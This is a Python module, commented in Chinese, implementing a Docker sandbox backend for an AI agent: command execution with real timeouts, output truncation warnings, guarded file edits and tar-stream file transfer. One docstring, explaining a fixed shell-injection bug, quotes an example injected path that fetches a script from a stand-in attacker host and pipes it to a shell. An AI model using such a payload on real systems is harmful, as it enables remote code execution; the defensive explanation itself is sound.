"""
Docker 沙箱后端
继承 deepagents BaseSandbox，通过 Docker SDK 在隔离容器中执行命令和操作文件。
容器名: erp-sandbox（由 SandboxManager 管理）.
"""
import docker
import base64
import io
import shlex
import tarfile
import json
import time
from typing import Optional

from deepagents.backends.sandbox import (
    BaseSandbox, ExecuteResponse,
    FileDownloadResponse, FileUploadResponse,
)
from deepagents.backends import DEFAULT_EXECUTE_TIMEOUT
from ..log_utils import sandbox_logger
from ..config import SANDBOX_WORK_DIR


# ============================================================
# execute 输出上限（一条链路两个消费端，所以放在模块级）
# ============================================================

#: `execute()` 返回文本的字符上限。**注意单位是字符而不是字节**：中文、替换符
#: （`errors="replace"` 之后的 U+FFFD）都按 1 计，所以"10 万字符"可能是 30 万字节。
#:
#: 做成模块常量的理由不是好看：`read_file` 的截断提示要**如实报出这个数字**，
#: 测试也要引用同一个值。留在函数体里当字面量时，改上限不会有任何测试变红 ——
#: 而提示文案里的数字就会变成谎话。
EXECUTE_OUTPUT_CAP_CHARS = 100_000

#: `execute()` 砍完输出后追加的裸标记。它只有"被砍了"这一个信息量，
#: 没有路径、没有砍掉多少、没有补救办法，所以 `read_file` 会在它后面再补一条完整说明。
EXECUTE_TRUNCATION_MARKER = "\n... [output truncated]"

# ------------------------------------------------------------
# 超时（P6 收口第四项，`docs/AUTH_DESIGN.md` 10.11）
# ------------------------------------------------------------
#
# 事实前提（`inspect` 实测，不是回忆）：
#   Container.exec_run(self, cmd, stdout, stderr, stdin, tty, privileged, user,
#                      detach, stream, socket, environment, workdir, demux)
#   APIClient.exec_start(self, exec_id, detach, tty, stream, socket, demux)
#   APIClient.exec_create(self, container, cmd, stdout, stderr, stdin, tty,
#                         privileged, user, environment, workdir, detach_keys)
# 三个签名里**都没有 timeout**。所以宿主机侧"等一会儿就不等了"只能做到
# 放弃读取，容器里的进程照样在跑（下次 `execute` 还会撞上同一个容器）；
# 真正能把进程收回来的办法是在容器内用 coreutils `timeout` 当入口进程，
# 由它发 SIGTERM/SIGKILL 给整个进程组。
#
# 传的是 argv **列表**而不是字符串，所以 `timeout` 这个包装不会被命令文本里的
# 元字符影响：命令仍然是 `bash -c` 的那一个参数，和改造前完全一样。
TIMEOUT_KILL_GRACE_SECONDS = 5      # `timeout -k`：TERM 之后多久补 KILL
TIMEOUT_EXIT_CODE = 124             # GNU timeout 的"到点了"固定退出码
TIMEOUT_KILLED_EXIT_CODE = 137      # 128+9：补刀，或进程被外部 SIGKILL（例如 OOM）杀掉


def _timeout_notice(seconds: int, exit_code: int, grace: int) -> str:
    """超时也要看得见（和 10.10 那条同一个理由：非零退出码本身不解释自己）。"""
    meaning = (
        "到点收到 SIGTERM"
        if exit_code == TIMEOUT_EXIT_CODE
        else f"到点后 {grace} 秒被 SIGKILL 补刀（也可能是容器内进程被外部 SIGKILL，例如 OOM）"
    )
    return (
        "\n\n"
        + "!" * 24
        + f"\n[已超时] 命令在 {seconds} 秒时被容器内 coreutils `timeout` 终止，"
        f"退出码 {exit_code} = {meaning}。\n"
        f"  - 这个退出码不是命令自己返回的，也不是『命令没找到』：`exec_run` 本身没有 timeout 参数，"
        "超时是这层包装出来的。\n"
        "  - 进程已经在容器里被杀掉，不是宿主只放弃了等待。\n"
        "  - 要更久：给这次调用显式传更大的 timeout（不传时用的是实例默认值，"
        "即 `CustomOpenSandbox(timeout=...)` 那个参数，默认 `DEFAULT_EXECUTE_TIMEOUT`）。\n"
        + "!" * 24
    )


def _read_file_truncation_notice(path: str) -> str:
    """`read_file` 读到截断内容时追加的显式提示（P2 遗留项，见 `docs/AUTH_DESIGN.md` 10.10）。

    这段文字是给**调用方**看的，其中调用方经常是模型：它必须能仅凭这段就知道
    "我手上的不是全文"、"缺了多少"、"该换哪条路"，而不是只看到一个 `[output truncated]`
    然后继续基于残缺内容做判断（或者更糟 —— 把它当全文写回去）。
    """
    return (
        "\n\n"
        + "!" * 24
        + f"\n[截断警告] 以上是 {path} 的前 {EXECUTE_OUTPUT_CAP_CHARS:,} 个字符，"
        "文件剩余部分**没有读到**。上面那行 `[output truncated]` 是同一次截断的裸标记，"
        "这条才是完整说明。\n"
        "  - 要全文：用 read_file_bytes(path) 或 download_files([path])"
        "（走 Docker tar 流，没有这个上限）。\n"
        "  - 要分段看：execute(\"sed -n '1,200p' <path>\") 之类先定位再读，"
        "或用 grep/glob 缩小范围。\n"
        "  - 千万别把这段结果当全文写回：那会把文件其余部分静默销毁"
        "（edit_file 已经按这条拒绝写回）。\n"
        + "!" * 24
    )


class CustomOpenSandbox(BaseSandbox):
    """
    Docker 容器沙箱后端

    通过 Docker SDK exec_run 在已运行的容器中执行命令。
    继承 BaseSandbox 后，ls/read/write/edit/glob/grep 等文件操作
    自动委托给 execute()（即 docker exec）。

    使用方式：
        backend = DockerSandboxBackend(container_name="erp-sandbox")
        result = backend.execute("python -c 'print(1+1)'")
    """

    def __init__(
        self,
        container_name: str = "erp-sandbox",
        work_dir: str = SANDBOX_WORK_DIR,
        timeout: int = DEFAULT_EXECUTE_TIMEOUT,
    ):
        self._container_name = container_name
        self._work_dir = work_dir
        self._default_timeout = timeout
        self._client: Optional[docker.DockerClient] = None
        self._container = None
        self._connect()

    def _connect(self):
        """连接到 Docker 容器"""
        try:
            self._client = docker.from_env()
            self._container = self._client.containers.get(self._container_name)
            if self._container.status != "running":
                raise RuntimeError(
                    f"Container '{self._container_name}' is not running "
                    f"(status: {self._container.status})"
                )
            # 确保工作目录存在
            self._container.exec_run(f"mkdir -p {self._work_dir}")
            sandbox_logger.info(
                f"Docker sandbox connected: {self._container_name} "
                f"({self._container.id[:12]})"
            )
        except docker.errors.NotFound:
            raise RuntimeError(
                f"Docker container '{self._container_name}' not found. "
                f"Please start it with:\n"
                f"  docker run -d --name {self._container_name} "
                f"-w {self._work_dir} python:3.11-slim sleep infinity"
            )
        except Exception as e:
            raise RuntimeError(f"Failed to connect to Docker sandbox: {e}")

    @property
    def id(self) -> str:
        """沙箱唯一标识"""
        if self._container:
            return self._container.id[:12]
        return "disconnected"

    @property
    def container_id(self) -> str:
        """容器完整ID（供 SandboxManager 使用）"""
        if self._container:
            return self._container.id
        return ""

    @property
    def container_name(self) -> str:
        """容器名称"""
        return self._container_name

    # ============================================================
    # 核心执行
    # ============================================================

    def _timeout_seconds(self, timeout: int | None) -> int:
        """这次调用的超时秒数：显式值优先，`None` 用实例默认。

        `None → self._default_timeout` 不是我自己定的口径，是 `BaseSandbox.execute` 的
        契约原文（"If `None`, uses the backend's default timeout"），也是本函数一直在
        docstring 里承诺的那句"None 使用默认值"。本轮修的就是"承诺了但没落地"。

        非正数**报错**而不是"当成没传"：`timeout=0` 想表达什么无从猜，
        而把它静默换成 120 秒正是本轮在修的那类问题。要"尽量不限"就给一个大值。
        """
        raw = self._default_timeout if timeout is None else timeout
        if isinstance(raw, bool) or not isinstance(raw, (int, float)):
            raise ValueError(f"timeout 必须是整数秒，收到 {raw!r}")
        seconds = int(raw)
        if seconds <= 0:
            raise ValueError(
                f"timeout 必须是正整数秒，收到 {raw!r}（换算成 {seconds}）；"
                f"想要『几乎不限时』请显式给一个大值，不要传 0 或负数"
            )
        return seconds

    def execute(
        self,
        command: str,
        *,
        timeout: int | None = None,
    ) -> ExecuteResponse:
        """
        在 Docker 容器中执行 shell 命令

        Args:
            command: shell 命令字符串
            timeout: 超时秒数（None 使用实例默认值 `self._default_timeout`）。
                **现在真的生效**：以前这个参数收下就丢，`exec_run` 从没收到它，
                传 5 秒和传 5 小时行为完全相同（`docs/AUTH_DESIGN.md` 10.11）。
                落地方式是在容器内用 coreutils `timeout` 当入口进程发信号，
                而不是在宿主放弃等待 —— 后者杀不掉容器里的进程。

        Returns:
            ExecuteResponse(output, exit_code, truncated)
        """
        if self._container is None:
            return ExecuteResponse(
                output="[沙箱未连接] 请先启动 Docker 容器",
                exit_code=-1,
            )

        seconds = self._timeout_seconds(timeout)

        try:
            # 在工作目录下执行命令。`timeout` 只包在 `bash -c` 外面一层：
            # cmd 是 argv 列表，所以命令文本里的元字符不会被再解析一次。
            started = time.monotonic()
            exec_result = self._container.exec_run(
                cmd=[
                    "timeout",
                    "-k", str(TIMEOUT_KILL_GRACE_SECONDS), str(seconds),
                    "bash", "-c", f"cd {self._work_dir} && {command}",
                ],
                demux=True,  # 分离 stdout/stderr
                workdir=self._work_dir,
            )
            elapsed = time.monotonic() - started

            exit_code = exec_result.exit_code
            stdout, stderr = exec_result.output

            # 合并输出
            output_parts = []
            if stdout:
                output_parts.append(
                    stdout.decode("utf-8", errors="replace")
                )
            if stderr:
                stderr_text = stderr.decode("utf-8", errors="replace")
                if stderr_text.strip():
                    output_parts.append(stderr_text)

            output = "\n".join(output_parts) if output_parts else ""

            # 截断过长输出。这里只置 `truncated` 标志并留一条裸标记；
            # "残缺内容不能当全文用"这个判断必须由**读侧**（read_file）来做，
            # 因为砍掉的那部分对每个调用方的含义不一样：`cat` 意味着读到的是残缺文件，
            # `find`/`grep` 意味着结果集不全，`ls` 意味着可能漏文件。
            truncated = False
            if len(output) > EXECUTE_OUTPUT_CAP_CHARS:
                output = output[:EXECUTE_OUTPUT_CAP_CHARS] + EXECUTE_TRUNCATION_MARKER
                truncated = True

            # 超时判定：退出码 + 墙上时钟**两个都要满足**才算。
            # 只看码会误报 —— 命令自己返回 124/137 很常见（`timeout 1 sleep 2`、
            # 容器内进程被 OOM 杀掉都是 137）；只看时间会漏报 —— 被杀的瞬间输出
            # 可能很短。两者同时成立时，只能是外面那层 `timeout` 动的手。
            hit_budget = elapsed >= max(seconds - 1, 0)
            timed_out = (
                (exit_code == TIMEOUT_EXIT_CODE or exit_code == TIMEOUT_KILLED_EXIT_CODE)
                and hit_budget
            )
            if timed_out:
                sandbox_logger.warning(
                    f"Sandbox command timed out after {seconds}s "
                    f"(exit={exit_code}): {command[:200]}"
                )
                output += _timeout_notice(seconds, exit_code, TIMEOUT_KILL_GRACE_SECONDS)

            return ExecuteResponse(
                output=output,
                exit_code=exit_code,
                truncated=truncated,
            )

        except Exception as e:
            sandbox_logger.error(f"Docker exec failed: {e}")
            return ExecuteResponse(
                output=f"[执行错误] {str(e)}",
                exit_code=-1,
            )

    # ============================================================
    # 文件操作 — 真实实现（通过 docker exec / tar 流）
    # ============================================================

    def read_file(self, path: str) -> str:
        """读取沙箱内文件内容（文本）。

        超过 `EXECUTE_OUTPUT_CAP_CHARS` 时**不再静默返回残缺内容**：文末会追加一段
        `[截断警告]`，写明"这只是前 N 个字符"、缺的是什么、以及该改走哪条路
        （`read_file_bytes` / `sed -n`）。P2 时留的遗留项，收口记录见
        `docs/AUTH_DESIGN.md` 10.10。

        为什么必须显式：`cat` 被砍时 exit_code 仍然是 0，所以"命令成功"不等于"读到全文"。
        调用方看不出差别，就会拿残缺内容继续判断 —— 更糟的是 `edit_file` 这类
        读-改-写会把残缺内容写回去，那不是"读到截断"而是**销毁原文其余部分**。
        """
        text, truncated = self._read_text(path)
        if not truncated:
            return text
        sandbox_logger.warning(
            f"read_file truncated at {EXECUTE_OUTPUT_CAP_CHARS} chars: {path}"
        )
        return text + _read_file_truncation_notice(path)

    def _read_text(self, path: str) -> tuple[str, bool]:
        """`read_file` 的内部实现：返回 (文本, 是否被 execute 截断)。

        单独拆出来是为了让 `edit_file` 能拿到**截断标志本身**而不是"带警告的文本" ——
        警告给人看，标志给代码判断用。两者混在一个返回值里迟早有人把警告写进文件。
        """
        resp = self.execute(f"cat {shlex.quote(path)}")
        if resp.exit_code != 0:
            raise FileNotFoundError(f"Cannot read file: {path} — {resp.output}")
        return resp.output, resp.truncated

    def read_file_bytes(self, path: str) -> bytes:
        """读取沙箱内文件内容（二进制）。

        这里**故意不走 shell**：以前是 `execute("base64 '<path>'")`，两个问题叠在一起 ——
        1. 路径里的单引号能把 `'<path>'` 闭合掉，`'; curl attacker | sh; '` 这种形态会在
           容器里执行任意命令（路径由模型给出，等同半可控输入）；
        2. `execute()` 把输出截断在 100_000 字符，base64 的体积是原文的 4/3，
           于是超过约 73KB 的文件读不出来。实测（74752B 起）截断点固定落在
           `100000 - 换行数 = 98717` 个数据字符上，`b64decode` 因此稳定抛
           `Invalid base64-encoded string: ... cannot be 1 more than a multiple of 4`
           —— 是**响亮地失败**而不是静默坏文件，但结果一样：图表 PNG 正好在这个
           尺寸附近，用户的下载请求直接报错。

        `get_archive` 是 Docker 自己的 tar 流接口：没有 shell、没有 100_000 字符上限，
        和写侧的 `put_archive` 对称。

        注：`read_file`（文本）仍走 `cat`、仍有同一个字符上限，但**不再静默** ——
        超限时文末会追加 `[截断警告]`（`EXECUTE_OUTPUT_CAP_CHARS`），`edit_file` 则会
        直接拒绝写回被截断的读取。要"完整且无 shell"的内容仍然只有这条 tar 流。
        """
        if self._container is None:
            raise FileNotFoundError(f"沙箱未连接，无法读取: {path}")
        try:
            bits, _stat = self._container.get_archive(path)
        except Exception as e:
            raise FileNotFoundError(f"Cannot read file: {path} — {e}")
        # get_archive 返回的是 tar 流；目录也会返回 tar，这里必须拒绝，
        # 否则调用方会拿到 tar 里第一个不相干的文件。
        raw = b"".join(bits)
        with tarfile.open(fileobj=io.BytesIO(raw), mode="r:*") as tar:
            members = [m for m in tar.getmembers() if m.isfile()]
            if not members:
                raise FileNotFoundError(f"不是普通文件（tar 内无文件成员）: {path}")
            if len(members) > 1:
                raise IsADirectoryError(f"路径对应一个目录而非单个文件: {path}")
            handle = tar.extractfile(members[0])
            if handle is None:
                raise FileNotFoundError(f"Cannot read file: {path}")
            return handle.read()

    def write_file(self, path: str, content: str | bytes) -> str:
        """写入内容到沙箱内文件（自动创建父目录）"""
        # 确保父目录存在
        dir_path = "/".join(path.rstrip("/").split("/")[:-1]) or "/"
        self.execute(f"mkdir -p {shlex.quote(dir_path)}")

        # base64 载荷本身是 [A-Za-z0-9+/=]，不存在转义问题；需要引号的只有路径。
        if isinstance(content, str):
            encoded = base64.b64encode(content.encode("utf-8")).decode("ascii")
        else:
            encoded = base64.b64encode(content).decode("ascii")
        resp = self.execute(
            f"echo {shlex.quote(encoded)} | base64 -d > {shlex.quote(path)}"
        )

        if resp.exit_code != 0:
            raise IOError(f"Cannot write file: {path} — {resp.output}")
        return f"OK: {path}"

    def list_dir(self, path: str = ".") -> list[str]:
        """列出沙箱内目录内容"""
        resp = self.execute(f"ls -1 {shlex.quote(path)}")
        if resp.exit_code != 0:
            raise FileNotFoundError(f"Cannot list dir: {path} — {resp.output}")
        items = [line.strip() for line in resp.output.strip().split("\n") if line.strip()]
        return items

    def file_exists(self, path: str) -> bool:
        """检查文件是否存在"""
        resp = self.execute(f"test -e {shlex.quote(path)} && echo YES || echo NO")
        return "YES" in resp.output

    def is_directory(self, path: str) -> bool:
        """检查路径是否为目录"""
        resp = self.execute(f"test -d {shlex.quote(path)} && echo YES || echo NO")
        return "YES" in resp.output

    def edit_file(self, path: str, old_text: str, new_text: str) -> str:
        """编辑文件：替换文本块。**读取被截断时拒绝写回**。

        这条守卫是"读-改-写"这个形状本身的必需品，不是可选加固：`write_file` 是整文件
        覆盖，所以只要读回来的内容是前 100_000 个字符，写回去就等于
        **把文件其余部分静默销毁**，而且 `old_text not in content` 那个检查根本拦不住 ——
        要替换的片段完全可能正好在前 100_000 个字符里，命中了才更危险。
        """
        content, truncated = self._read_text(path)
        if truncated:
            raise IOError(
                f"拒绝编辑 {path}：读取被截断（只拿到前 "
                f"{EXECUTE_OUTPUT_CAP_CHARS:,} 个字符），写回会销毁文件其余部分。"
                f"请改用 read_file_bytes + write_file（tar 流，无此上限），"
                f"或在容器内就地替换（sed / python）。"
            )
        if old_text not in content:
            return f"Error: old_text not found in {path}"
        content = content.replace(old_text, new_text, 1)
        return self.write_file(path, content)

    def glob(self, pattern: str, base_path: str = ".") -> list[str]:
        """文件模式匹配（支持递归）"""
        resp = self.execute(
            f"find {shlex.quote(base_path)} -path {shlex.quote(pattern)} "
            f"-type f 2>/dev/null | head -200"
        )
        if resp.exit_code != 0:
            return []
        return [line.strip() for line in resp.output.strip().split("\n") if line.strip()]

    def grep(self, pattern: str, path: str = ".", recursive: bool = True) -> list[str]:
        """在文件中搜索文本模式"""
        flag = "-rn" if recursive else "-n"
        resp = self.execute(
            f"grep {flag} {shlex.quote(pattern)} {shlex.quote(path)} 2>/dev/null | head -100"
        )
        if resp.exit_code != 0:
            return []
        return [line.strip() for line in resp.output.strip().split("\n") if line.strip()]

    def mkdir(self, path: str) -> str:
        """创建目录（含父目录）"""
        resp = self.execute(f"mkdir -p {shlex.quote(path)}")
        if resp.exit_code != 0:
            raise IOError(f"Cannot mkdir: {path} — {resp.output}")
        return f"OK: {path}"

    def rm(self, path: str) -> str:
        """删除文件或目录"""
        resp = self.execute(f"rm -rf {shlex.quote(path)}")
        if resp.exit_code != 0:
            raise IOError(f"Cannot rm: {path} — {resp.output}")
        return f"OK: removed {path}"

    def cp(self, src: str, dst: str) -> str:
        """复制文件或目录"""
        resp = self.execute(f"cp -r {shlex.quote(src)} {shlex.quote(dst)}")
        if resp.exit_code != 0:
            raise IOError(f"Cannot cp: {src} -> {dst} — {resp.output}")
        return f"OK: {src} -> {dst}"

    def mv(self, src: str, dst: str) -> str:
        """移动文件或目录"""
        resp = self.execute(f"mv {shlex.quote(src)} {shlex.quote(dst)}")
        if resp.exit_code != 0:
            raise IOError(f"Cannot mv: {src} -> {dst} — {resp.output}")
        return f"OK: {src} -> {dst}"

    def cat(self, path: str) -> str:
        """读取文件内容（同 `read_file`，含超限时的 `[截断警告]`）"""
        return self.read_file(path)

    def pwd(self) -> str:
        """获取当前工作目录"""
        resp = self.execute("pwd")
        return resp.output.strip()

    def env(self) -> str:
        """获取沙箱环境变量"""
        resp = self.execute("env")
        return resp.output

    def pip_install(self, package: str) -> str:
        """安装 Python 包"""
        resp = self.execute(f"pip install {shlex.quote(package)} -q", timeout=120)
        if resp.exit_code != 0:
            return f"pip install failed: {resp.output}"
        return f"OK: installed {package}"

    def python_exec(self, script: str) -> ExecuteResponse:
        """执行 Python 脚本（写入临时文件再运行）"""
        self.write_file("/tmp/_sandbox_script.py", script)
        return self.execute("python /tmp/_sandbox_script.py", timeout=60)

    def go_exec(self, code: str) -> ExecuteResponse:
        """执行 Go 代码"""
        self.write_file("/tmp/_sandbox_main.go", code)
        return self.execute("cd /tmp && go run _sandbox_main.go", timeout=60)

    def node_exec(self, code: str) -> ExecuteResponse:
        """执行 Node.js 代码"""
        self.write_file("/tmp/_sandbox_script.js", code)
        return self.execute("node /tmp/_sandbox_script.js", timeout=60)

    # ============================================================
    # 生命周期
    # ============================================================

    def ping(self) -> bool:
        """健康检查：容器是否仍在运行"""
        try:
            if self._container is None:
                return False
            self._container.reload()
            return self._container.status == "running"
        except Exception:
            return False

    def destroy(self):
        """断开连接（不销毁容器，容器由 SandboxManager 管理）"""
        self._container = None
        if self._client:
            self._client.close()
            self._client = None
        sandbox_logger.info("Docker sandbox disconnected")

    def destroy_container(self):
        """强制停止并删除容器（由 SandboxManager 调用）"""
        if self._container:
            try:
                self._container.stop(timeout=5)
                self._container.remove(force=True)
                sandbox_logger.info(f"Container destroyed: {self._container_name}")
            except Exception as e:
                sandbox_logger.warning(f"Error destroying container: {e}")
            finally:
                self._container = None
        if self._client:
            self._client.close()
            self._client = None

    # ============================================================
    # 文件上传/下载（tar 流方式，高效可靠）
    # ============================================================

    def download_files(self, paths: list[str]) -> list[FileDownloadResponse]:
        """从容器中下载文件（与 read_file_bytes 同一条 tar 流路径）"""
        results = []
        for path in paths:
            try:
                results.append(
                    FileDownloadResponse(path=path, content=self.read_file_bytes(path), error=None)
                )
            except Exception as e:
                results.append(FileDownloadResponse(path=path, content=None, error=str(e)))
        return results

    def download_file_to_host(self, remote_path: str, local_path: str) -> str:
        """从沙箱下载文件到宿主机指定路径"""
        try:
            content = self.read_file_bytes(remote_path)
            from pathlib import Path
            Path(local_path).parent.mkdir(parents=True, exist_ok=True)
            Path(local_path).write_bytes(content)
            return f"OK: {remote_path} -> {local_path}"
        except Exception as e:
            return f"Download failed: {e}"

    def upload_files(self, files: list[tuple[str, bytes]]) -> list[FileUploadResponse]:
        """上传文件到容器（tar 流方式）"""
        results = []
        for path, content in files:
            try:
                dir_name = "/".join(path.rstrip("/").split("/")[:-1]) or "/"
                file_name = path.split("/")[-1]

                tar_stream = io.BytesIO()
                with tarfile.open(fileobj=tar_stream, mode="w") as tar:
                    info = tarfile.TarInfo(name=file_name)
                    info.size = len(content)
                    tar.addfile(info, io.BytesIO(content))
                tar_stream.seek(0)

                self._container.put_archive(dir_name, tar_stream.read())
                results.append(FileUploadResponse(path=path, error=None))
            except Exception as e:
                results.append(FileUploadResponse(path=path, error=str(e)))
        return results

    def upload_directory(self, local_dir: str, remote_dir: str) -> str:
        """上传整个目录到沙箱（tar 打包传输）"""
        from pathlib import Path
        local_path = Path(local_dir)
        if not local_path.exists():
            return f"Error: local directory not found: {local_dir}"

        tar_stream = io.BytesIO()
        with tarfile.open(fileobj=tar_stream, mode="w:gz") as tar:
            tar.add(str(local_path), arcname=".")
        tar_stream.seek(0)

        try:
            self.execute(f"mkdir -p {shlex.quote(remote_dir)}")
            self._container.put_archive(remote_dir, tar_stream.read())
            return f"OK: uploaded {local_dir} -> {remote_dir}"
        except Exception as e:
            return f"Upload directory failed: {e}"


# 向后兼容别名
DockerSandboxBackend = CustomOpenSandbox
